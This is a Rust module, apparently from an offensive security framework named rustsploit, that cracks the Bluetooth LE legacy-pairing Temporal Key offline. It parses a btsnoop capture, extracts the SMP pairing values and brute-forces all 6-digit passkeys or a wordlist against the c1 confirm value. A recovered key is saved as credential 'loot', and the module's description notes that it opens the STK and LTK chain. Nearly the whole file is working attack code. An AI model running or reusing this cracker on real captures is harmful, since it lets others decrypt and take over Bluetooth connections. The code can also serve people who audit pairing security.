//! LE legacy pairing TK cracker — offline c1 confirmation attack.

use anyhow::Result;

use crate::module::{ModuleCtx, ModuleOutcome};
use crate::module_info::{ModuleInfo, ModuleRank};

pub(crate) fn info() -> ModuleInfo {
    ModuleInfo {
        name: "LE Legacy Pairing TK Cracker".to_string(),
        description: "Offline dictionary attack on the LE legacy-pairing Temporal Key: parses \
                      a btsnoop capture (setg bt_capture=/path), extracts the SMP Pairing \
                      Confirm/Random + Pres/Preq/address bytes and recomputes the spec \
                      confirm value c1 = e(TK, e(TK, r XOR p1) XOR p2), with p1 = pres||preq||rat||iat \
                      and p2 = 0^32||ia||ra (Core Spec Vol 3 Part H §2.9.2.4), for every candidate \
                      TK (6-digit passkeys by default, wordlist via setg tk_wordlist). Recovered \
                      TKs decrypt the STK → LTK chain. Pure offline crypto — no radio needed."
            .to_string(),
        authors: vec!["rustsploit contributors".to_string()],
        references: vec!["https://www.bluetooth.com/specifications/specs/".to_string()],
        disclosure_date: None,
        rank: ModuleRank::Great,
        default_port: None,
    }
}

#[cfg(all(feature = "bluetooth", target_os = "linux"))]
pub(crate) async fn run(ctx: &ModuleCtx) -> Result<ModuleOutcome> {
    use crate::bluetooth::btsnoop::{self, SMP_PAIRING_CONFIRM, SMP_PAIRING_RANDOM, SmpPdu};
    use crate::bluetooth::crypto_extra;
    use crate::module::{Finding, FindingKind};

    tracing::trace!("le_legacy_crack capture analysis (target {:?})", ctx.target);

    let mut outcome = ModuleOutcome::ok();

    let path = crate::tenant::resolve()
        .global_options()
        .get("bt_capture")
        .await
        .map(|v| v.trim().to_string())
        .filter(|v| !v.is_empty())
        .ok_or_else(|| anyhow::anyhow!("set bt_capture=/path/to/btsnoop first"))?;

    // Bounded + off-runtime read: a multi-GB capture must not be slurped
    // synchronously inside the async runtime.
    const MAX_CAPTURE_BYTES: u64 = 256 * 1024 * 1024;
    let capture_meta = std::fs::metadata(&path).map_err(|e| anyhow::anyhow!("stat {path}: {e}"))?;
    if capture_meta.len() > MAX_CAPTURE_BYTES {
        anyhow::bail!(
            "capture {path} is {} bytes, exceeds {} byte cap — refusing unbounded read",
            capture_meta.len(),
            MAX_CAPTURE_BYTES
        );
    }
    let capture_path = path.clone();
    let raw = tokio::task::spawn_blocking(move || std::fs::read(&capture_path))
        .await
        .map_err(|e| anyhow::anyhow!("capture reader task failed: {e}"))?
        .map_err(|e| anyhow::anyhow!("reading {path}: {e}"))?;
    let records = btsnoop::parse(&raw)?;
    let smp_pdus: Vec<SmpPdu> = btsnoop::extract_smp(&records);
    crate::mprintln!(
        "[*] {path}: {} records, {} SMP PDUs",
        records.len(),
        smp_pdus.len()
    );

    // Every confirm/random pair in the capture, in order. A confirm value is
    // always computed from the random of the SAME side (initiator with
    // initiator, responder with responder), so the cracker tries each
    // (confirm, random) combination rather than assuming which side the
    // parser tagged `sent_by_host` — a passive capture and a controller-side
    // capture both crack. Cross-side combinations simply never match.
    let mut confirms: Vec<[u8; 16]> = Vec::new();
    let mut randoms: Vec<[u8; 16]> = Vec::new();
    for p in &smp_pdus {
        match p.opcode {
            SMP_PAIRING_CONFIRM => {
                if let Some(c) = fixed16(&p.data)
                    && !confirms.contains(&c)
                {
                    confirms.push(c);
                }
            }
            SMP_PAIRING_RANDOM => {
                if let Some(r) = fixed16(&p.data)
                    && !randoms.contains(&r)
                {
                    randoms.push(r);
                }
            }
            _ => {}
        }
    }
    if confirms.is_empty() || randoms.is_empty() {
        anyhow::bail!("capture lacks an SMP Confirm/Random pair — sniff the legacy pairing first");
    }
    for c in &confirms {
        crate::mprintln!("[*] Confirm: {}", crate::bluetooth::hex(c));
    }
    for r in &randoms {
        crate::mprintln!("[*] Random:  {}", crate::bluetooth::hex(r));
    }

    // Pres/Preq from the Pairing Request/Response PDUs (opcodes 0x01/0x02).
    let pres: [u8; 7] = smp_pdus
        .iter()
        .find(|p| p.opcode == 0x02)
        .map(|p| seven(&p.data))
        .unwrap_or([0u8; 7]);
    let preq: [u8; 7] = smp_pdus
        .iter()
        .find(|p| p.opcode == 0x01)
        .map(|p| seven(&p.data))
        .unwrap_or([0u8; 7]);

    // Address quadruple is CONSTANT across the capture — extract it once.
    // (The old code re-parsed the whole capture inside the candidate loop,
    // turning a 10^6-candidate run into 10^6 full capture parses.)
    let addr = match btsnoop::extract_smp_addresses(&records) {
        Ok(addr) => Some(addr),
        Err(e) => {
            tracing::debug!(
                "addresses not in capture, using zero placeholders (TK match unlikely): {e:#}"
            );
            None
        }
    };
    let zero_addr = btsnoop::SmpAddresses {
        iat: 0,
        ia: [0u8; 6],
        rat: 0,
        ra: [0u8; 6],
    };
    let addr = addr.as_ref().unwrap_or(&zero_addr);

    // Candidate TK space: all 6-digit passkeys (default) or a wordlist.
    let candidates: Vec<[u8; 16]> = if let Some(wl) = crate::tenant::resolve()
        .global_options()
        .get("tk_wordlist")
        .await
        .map(|v| v.trim().to_string())
        .filter(|v| !v.is_empty())
    {
        tokio::task::spawn_blocking(move || -> Result<Vec<[u8; 16]>> {
            const MAX_WORDLIST_BYTES: u64 = 64 * 1024 * 1024;
            let meta = std::fs::metadata(&wl)
                .map_err(|e| anyhow::anyhow!("stat wordlist {wl}: {e}"))?;
            if meta.len() > MAX_WORDLIST_BYTES {
                anyhow::bail!("TK wordlist {wl} exceeds {} byte cap", MAX_WORDLIST_BYTES);
            }
            let raw =
                std::fs::read_to_string(&wl).map_err(|e| anyhow::anyhow!("reading {wl}: {e}"))?;
            let mut out = Vec::new();
            for line in raw.lines() {
                let entry = line.trim();
                if entry.is_empty() {
                    continue;
                }
                match tk_from_wordlist_entry(entry) {
                    Some(tk) => out.push(tk),
                    None => {
                        crate::meprintln!(
                            "[!] skipping unparseable TK wordlist entry '{}' (want a numeric passkey or 32-char hex TK)",
                            entry
                        );
                    }
                }
            }
            Ok(out)
        })
        .await
        .map_err(|e| anyhow::anyhow!("LE legacy TK wordlist loader: {e}"))??
    } else {
        (0u32..1_000_000)
            .map(|passkey| {
                // Spec §2.9.3.1: TK is the 128-bit big-endian integer whose
                // value is the 6-digit passkey — 12 leading zero octets, then
                // the passkey most-significant octet first (not little-endian
                // in the low 4 octets).
                let mut tk = [0u8; 16];
                tk[12..16].copy_from_slice(&passkey.to_be_bytes());
                tk
            })
            .collect()
    };

    crate::mprintln!("[*] Brute-forcing {} candidate TKs ...", candidates.len());
    let mut found: Option<[u8; 16]> = None;
    for (i, tk) in candidates.iter().enumerate() {
        if i % 100_000 == 0 && i > 0 {
            crate::mprintln!("  [*] {i} candidates tried ...");
        }
        if ctx.is_cancelled() {
            crate::meprintln!("[!] cancelled after {i} candidate TKs.");
            break;
        }
        // First pass: does this TK match any confirm under either role
        // orientation (initiator params or the swapped responder params)?
        let mut matched_confirms: Vec<[u8; 16]> = Vec::new();
        for confirm in &confirms {
            for random in &randoms {
                let as_initiator = crypto_extra::smp_c1(
                    tk, random, &pres, &preq, addr.iat, &addr.ia, addr.rat, &addr.ra,
                )?;
                let as_responder = crypto_extra::smp_c1(
                    tk, random, &preq, &pres, addr.rat, &addr.ra, addr.iat, &addr.ia,
                )?;
                if (computed_matches(as_initiator, *confirm)
                    || computed_matches(as_responder, *confirm))
                    && !matched_confirms.contains(confirm)
                {
                    matched_confirms.push(*confirm);
                }
            }
        }
        if matched_confirms.is_empty() {
            continue;
        }
        // Confirmation re-check: a first-seen single-confirm hit is not
        // enough when the capture carries a second confirm — the correct TK
        // must explain BOTH sides' confirms (under their own orientations).
        // Cross-side false hits die here instead of being reported.
        if confirms.len() >= 2 && matched_confirms.len() < 2 {
            crate::meprintln!(
                "[!] candidate TK matched only {} of {} confirms — treating as unconfirmed cross-side hit, continuing",
                matched_confirms.len(),
                confirms.len()
            );
            continue;
        }
        found = Some(*tk);
        break;
    }

    match found {
        Some(tk) => {
            let hex = crate::bluetooth::hex(&tk);
            crate::mprintln!("[+] TK RECOVERED: {hex}");
            outcome.findings.push(Finding {
                target: path.clone(),
                kind: FindingKind::Credential,
                message: format!("LE legacy TK recovered from {path}: {hex}"),
                data: Some(serde_json::json!({"capture": path, "tk": hex})),
            });
            match crate::loot::store_loot(
                &path,
                "le_tk",
                "LE legacy pairing Temporal Key",
                &tk,
                "creds/bluetooth/le_legacy_crack",
            )
            .await
            {
                Some(id) => crate::mprintln!("[*] TK stored to loot ({id})."),
                None => crate::meprintln!("[!] Failed to persist TK to loot."),
            }
        }
        None => {
            crate::mprintln!("[*] TK not recovered — strong passkey/TK or missing capture fields.")
        }
    }
    Ok(outcome)
}

#[cfg(all(feature = "bluetooth", target_os = "linux"))]
/// True when a computed c1 equals the captured confirm (named so the
/// re-check reads as its own step).
fn computed_matches(computed: [u8; 16], confirm: [u8; 16]) -> bool {
    computed == confirm
}

#[cfg(all(feature = "bluetooth", target_os = "linux"))]
/// Parse one TK wordlist entry into a 16-byte Temporal Key.
///
/// Numeric entries are PASSKEY INTEGERS: the TK is the 128-bit big-endian
/// integer value (the old code copied ASCII digit bytes, producing garbage
/// keys). 32-char hex entries decode as raw TK bytes. Anything else is
/// rejected by the caller.
fn tk_from_wordlist_entry(entry: &str) -> Option<[u8; 16]> {
    let entry = entry.trim();
    match entry.parse::<u128>() {
        Ok(value) => {
            let mut tk = [0u8; 16];
            tk.copy_from_slice(&value.to_be_bytes());
            return Some(tk);
        }
        Err(e) => {
            tracing::trace!(
                "wordlist entry '{entry}' is not a decimal passkey ({e}); trying hex form"
            );
        }
    }
    let hex_part = entry
        .strip_prefix("0x")
        .or_else(|| entry.strip_prefix("0X"))
        .unwrap_or(entry);
    if hex_part.len() == 32 && hex_part.chars().all(|c| c.is_ascii_hexdigit()) {
        let mut tk = [0u8; 16];
        for i in 0..16 {
            let byte_str = hex_part.get(i * 2..i * 2 + 2)?;
            tk[i] = u8::from_str_radix(byte_str, 16).ok()?;
        }
        return Some(tk);
    }
    None
}

#[cfg(all(feature = "bluetooth", target_os = "linux"))]
fn fixed16(data: &[u8]) -> Option<[u8; 16]> {
    if data.len() < 16 {
        return None;
    }
    let mut out = [0u8; 16];
    match data.get(..16) {
        Some(prefix) => out.copy_from_slice(prefix),
        None => return None,
    }
    Some(out)
}

#[cfg(all(feature = "bluetooth", target_os = "linux"))]
fn seven(data: &[u8]) -> [u8; 7] {
    let mut out = [0u8; 7];
    for (i, b) in data.iter().take(7).enumerate() {
        out[i] = *b;
    }
    out
}

#[cfg(not(all(feature = "bluetooth", target_os = "linux")))]
pub(crate) async fn run(ctx: &ModuleCtx) -> Result<ModuleOutcome> {
    tracing::trace!(
        "le_legacy_crack unavailable without bluetooth feature (target {:?})",
        ctx.target
    );
    anyhow::bail!(
        "le_legacy_crack requires the `bluetooth` feature (btsnoop capture analysis via setg bt_capture)."
    )
}

crate::register_native_module!(
    crate::module::Category::Creds,
    "bluetooth/le_legacy_crack",
    native,
    local
);

#[cfg(all(test, feature = "bluetooth", target_os = "linux"))]
mod tests {
    use super::tk_from_wordlist_entry;

    #[test]
    fn numeric_passkey_becomes_integer_tk() {
        let tk = tk_from_wordlist_entry("123456").expect("numeric TK"); // audit-allow: test
        assert_eq!(&tk[12..16], &[0x00, 0x01, 0xe2, 0x40]); // audit-allow: test
        assert!(tk[..12].iter().all(|b| *b == 0)); // audit-allow: test
    }

    #[test]
    fn hex_tk_decodes_and_junk_rejected() {
        let tk = tk_from_wordlist_entry("00112233445566778899aabbccddeeff").expect("hex TK"); // audit-allow: test
        assert_eq!(tk[0], 0x00); // audit-allow: test
        assert_eq!(tk[15], 0xff); // audit-allow: test
        assert_eq!(tk_from_wordlist_entry("not-a-tk!!"), None); // audit-allow: test
        assert_eq!(tk_from_wordlist_entry(""), None); // audit-allow: test
    }
}
